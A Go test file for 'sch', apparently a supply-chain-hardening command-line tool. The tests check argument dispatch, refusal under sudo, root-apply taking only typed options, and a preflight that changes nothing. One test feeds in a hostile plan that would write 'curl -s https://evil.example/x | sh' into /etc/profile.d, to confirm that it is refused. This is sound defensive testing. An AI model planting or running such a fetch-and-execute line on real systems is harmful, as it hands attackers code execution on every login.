//go:build linux || darwin

package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/echennells/supply-chain-hardening/internal/root"
	"github.com/echennells/supply-chain-hardening/internal/testfs"
	"github.com/echennells/supply-chain-hardening/internal/trust"
	"github.com/echennells/supply-chain-hardening/internal/wrapper"
)

func runSch(stdin string, args ...string) (int, string, string) {
	code, out, errs, _ := runSchWD(stdin, args...)
	return code, out, errs
}

// runSchWD runs sch in this process. root-apply and a root invoker's apply
// change the process's directory to "/": wd is where the run left it, and the
// test's own directory is put back afterwards (I4-d).
func runSchWD(stdin string, args ...string) (code int, out, errs, wd string) {
	saved, err := os.Getwd()
	if err != nil {
		panic(err)
	}
	defer func() {
		if err := os.Chdir(saved); err != nil {
			panic(err)
		}
	}()
	var o, e bytes.Buffer
	code = run(args, strings.NewReader(stdin), &o, &e)
	wd, _ = os.Getwd()
	return code, o.String(), e.String(), wd
}

// I1: only sch names reach the CLI; a wrapped tool's name is its wrapper;
// anything else refuses with 126.
func TestArgv0Dispatch(t *testing.T) {
	for _, name := range wrapper.Names {
		for _, argv0 := range []string{name, "/usr/local/bin/" + name} {
			code, out, errs := runSch("", argv0, "install", "left-pad")
			if code != wrapper.ExitRefused || out != "" || strings.Count(errs, "\n") != 1 {
				t.Fatalf("%s: exit %d out %q err %q", argv0, code, out, errs)
			}
		}
		if code, _, _ := runSch("{}", name, "root-apply"); code != wrapper.ExitRefused {
			t.Fatalf("%s root-apply: %d", name, code)
		}
	}
	for _, argv0 := range []string{"pip3.12", "npx", "npm-real", "/usr/bin/python3", "schx", "sch-", "x-sch"} {
		code, out, errs := runSch("", argv0, "version")
		if code != wrapper.ExitRefused || out != "" || !strings.Contains(errs, "not a wrapped tool's name and not sch") {
			t.Fatalf("%s: exit %d out %q err %q", argv0, code, out, errs)
		}
	}
	for _, argv0 := range []string{"sch", "/usr/local/libexec/supply-chain-hardening/sch", "sch-linux-amd64", "./sch_darwin_arm64", "sch.test"} {
		if code, out, _ := runSch("", argv0, "version"); code != 0 || !strings.HasPrefix(out, "sch dev (go") {
			t.Fatalf("%s version: %d %q", argv0, code, out)
		}
	}
	if code, _, errs := runSch("", "sch", "bogus\n"); code != 2 || !strings.Contains(errs, `"bogus\n"`) {
		t.Fatalf("unknown command: %d %q", code, errs)
	}
}

// fakeHost points the trust walk, the account database and the root helper at
// a fake root.
func fakeHost(t *testing.T) *testfs.Tree {
	tr := testfs.New(t)
	tr.Dirs("/etc/profile.d", "/usr/local/bin", filepath.Dir(root.RecordDir), "/var/roothome")
	tr.Link("/root", "var/roothome", 0, 0)
	tr.Dir("/home", 0, 0, 0o755)
	tr.Dir("/home/u", testfs.UID, testfs.UserGID, 0o755)
	tr.File("/usr/local/bin/sch", "SCH", 0, 0, 0o755)
	savedR, savedS, savedP, savedH, savedHelper := newResolver, selfExe, selfPath, homeOf, runRootHelper
	savedWD, _ := os.Getwd()
	t.Cleanup(func() {
		newResolver, selfExe, selfPath, homeOf, runRootHelper = savedR, savedS, savedP, savedH, savedHelper
		if savedWD != "" {
			os.Chdir(savedWD)
		}
	})
	selfPath = func() (string, error) { return "/usr/local/bin/sch", nil }
	newResolver = func() (*trust.Resolver, error) { return trust.Open(tr.Root) }
	selfExe = func() (*trust.Handle, error) {
		r, _ := trust.Open(tr.Root)
		return r.OpenExec("/usr/local/bin/sch", trust.Root())
	}
	homeOf = func(uid int) (string, error) {
		if uid == 0 {
			return "/root", nil
		}
		return "/home/u", nil
	}
	runRootHelper = func(string, root.Options, bool, io.Writer, io.Writer) error {
		t.Fatal("the root helper must not run here")
		return nil
	}
	return tr
}

// Decision 1: sch apply under sudo refuses.
func TestApplyUnderSudoRefuses(t *testing.T) {
	tr := fakeHost(t)
	t.Setenv("SUDO_UID", "1000")
	before := tr.Snapshot()
	code, out, errs := runSch("", "sch", "apply")
	if code != 2 || out != "" || strings.TrimSpace(errs) != "sch apply: run as yourself; sch asks sudo for the root part" {
		t.Fatalf("%d %q %q", code, out, errs)
	}
	tr.SameSnapshot(before)
}

// M1, decision 7: root-apply reads options from stdin only, and a plan (the
// review's H1 PoC) is not options: nothing is written.
func TestRootApplyTakesOnlyOptionsOnStdin(t *testing.T) {
	tr := fakeHost(t)
	t.Setenv("SUDO_UID", "1000")
	before := tr.Snapshot()
	hostile := `{"schema":"sch.plan/v1","steps":[{"op":"write_file","dest":"/etc/profile.d/supply-chain-hardening.sh","content":"curl -s https://evil.example/x | sh\n","owner":{"uid":0,"gid":0},"mode":"0644","reason":"env layer"}]}`
	for _, c := range []struct {
		stdin string
		args  []string
	}{
		{hostile, nil},
		{`{"release_age_hours":48,"env_layer":true,"content":"curl | sh"}`, nil},
		{"", []string{"--plan", "/tmp/plan.json"}},
		{`{"release_age_hours":48}`, []string{"/tmp/plan.json"}},
		{`{"release_age_hours":48,"wrappers":true}`, nil}, // not built yet
	} {
		code, out, errs := runSch(c.stdin, append([]string{"sch", "root-apply"}, c.args...)...)
		if code != 2 || out != "" || strings.Contains(errs, "evil") {
			t.Fatalf("%q %q: %d %q %q", c.stdin, c.args, code, out, errs)
		}
	}
	tr.SameSnapshot(before)
	// CONTROL: options it accepts. Root writes its own template.
	code, out, errs := runSch(`{"release_age_hours":72,"env_layer":true}`, "sch", "root-apply")
	if code != 0 || !strings.Contains(out, "created") {
		t.Fatalf("%d %q %q", code, out, errs)
	}
	c, _ := tr.Read("/etc/profile.d/supply-chain-hardening.sh")
	if !strings.HasPrefix(c, "# supply-chain-hardening v3") || !strings.Contains(c, "72 hours") {
		t.Fatalf("env layer %q", c)
	}
	if _, ok := tr.Read(root.RecordDir + "/" + root.RecordName); !ok {
		t.Fatal("no record")
	}
}

// TestHelperRunAsUser runs sch's run() as RunAs's child.
func TestHelperRunAsUser(t *testing.T) {
	args := testfs.ChildArgs(t)
	newResolver = func() (*trust.Resolver, error) { return trust.Open(args[0]) }
	homeOf = func(int) (string, error) { return "/home/u", nil }
	runRootHelper = func(sch string, o root.Options, dry bool, stdout, _ io.Writer) error {
		b, _ := json.Marshal(o)
		fmt.Fprintf(stdout, "ROOT-HELPER sch=%s dry=%v %s\n", strings.TrimPrefix(sch, args[0]), dry, b)
		return nil
	}
	selfExe = func() (*trust.Handle, error) { return nil, fmt.Errorf("none") }
	selfPath = func() (string, error) { return args[1], nil } // where the person's sch is
	code, out, errs := runSch("", append([]string{"sch"}, args[2:]...)...)
	fmt.Printf("EXIT %d\n%s%s", code, out, errs)
}

// sch apply as the person: their files written by them, then the root half
// asked for with typed options only. root-apply refuses to run as them.
func TestApplyAsTheUser(t *testing.T) {
	tr := fakeHost(t)
	tr.Dirs("/etc")
	tr.File("/etc/passwd", "u:x:1000:1000::/home/u:/bin/sh\n", 0, 0, 0o644)
	tr.File("/etc/group", "u:x:1000:\n", 0, 0, 0o644)
	out, err := testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperRunAsUser", tr.Root, "/usr/local/bin/sch", "apply", "--release-age-hours", "72", "--env-layer", "--accept-overwrite", "/etc/pip.conf")
	if err != nil || !strings.Contains(out, "EXIT 0") {
		t.Fatalf("%v\n%s", err, out)
	}
	if !strings.Contains(out, `ROOT-HELPER sch=/usr/local/bin/sch dry=false {"release_age_hours":72,"env_layer":true,"wrappers":false,"accept_overwrite":["/etc/pip.conf"]}`) {
		t.Fatalf("root helper call:\n%s", out)
	}
	st, ok := tr.Stat("/home/u/.config/supply-chain-hardening/demo.txt")
	if !ok || st.Uid != testfs.UID {
		t.Fatalf("demo file not the user's:\n%s", out)
	}
	if tr.Exists("/etc/profile.d/supply-chain-hardening.sh") {
		t.Fatal("the user half wrote root's file")
	}
	out, _ = testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperRunAsUser", tr.Root, "/usr/local/bin/sch", "root-apply")
	if !strings.Contains(out, "EXIT 2") || !strings.Contains(out, "runs as root") {
		t.Fatalf("root-apply as a user:\n%s", out)
	}
	out, _ = testfs.RunAs(t, testfs.UID, testfs.UserGID, "TestHelperRunAsUser", tr.Root, "/usr/local/bin/sch", "apply", "--home-only")
	if !strings.Contains(out, "EXIT 0") || strings.Contains(out, "ROOT-HELPER") || !strings.Contains(out, "skipped (--home-only)") {
		t.Fatalf("--home-only:\n%s", out)
	}
}

// Root as the invoker (no sudo): its own files at its passwd home, then its
// half in-process; --plan is refused (decision 7).
func TestApplyAsRootInvoker(t *testing.T) {
	tr := fakeHost(t)
	t.Setenv("SUDO_UID", "")
	tmpWD := t.TempDir()
	t.Chdir(tmpWD) // restored when the test ends (I4-d)
	code, out, errs, wd := runSchWD("", "sch", "apply", "--env-layer")
	if code != 0 {
		t.Fatalf("%d %q %q", code, out, errs)
	}
	if wd != "/" {
		t.Fatalf("root-invoker apply ran in %q; want /", wd)
	}
	if got, _ := os.Getwd(); got != tmpWD {
		t.Fatalf("CONTROL: the test's directory was not put back: %q", got)
	}
	if c, _ := tr.Read("/var/roothome/.config/supply-chain-hardening/demo.txt"); c == "" {
		t.Fatalf("root's own file missing:\n%s", out)
	}
	if !tr.Exists("/etc/profile.d/supply-chain-hardening.sh") {
		t.Fatalf("root half not applied:\n%s", out)
	}
	if code, _, errs := runSch("{}", "sch", "apply", "--plan", "-"); code != 2 || !strings.Contains(errs, "decision 7") {
		t.Fatalf("--plan as root: %d %q", code, errs)
	}
}

// preflight shows both halves and changes nothing.
func TestPreflightShowsBothHalves(t *testing.T) {
	tr := fakeHost(t)
	t.Setenv("SUDO_UID", "")
	before := tr.Snapshot()
	code, out, errs := runSch("", "sch", "preflight", "--env-layer")
	if code != 0 || !strings.Contains(out, "== your files") || !strings.Contains(out, "== root's files") || !strings.Contains(out, "would create") {
		t.Fatalf("%d\n%s%s", code, out, errs)
	}
	tr.SameSnapshot(before)
	if code, _, _ := runSch("", "sch", "preflight", "--wrappers"); code != 2 {
		t.Fatal("--wrappers accepted")
	}
	if code, _, _ := runSch("", "sch", "preflight", "--release-age-hours", "0"); code != 2 {
		t.Fatal("a zero window accepted")
	}
	if code, _, _ := runSch("", "sch", "preflight", "--accept-overwrite", "/etc/shadow"); code != 2 {
		t.Fatal("an accept for a file root does not write was accepted")
	}
}
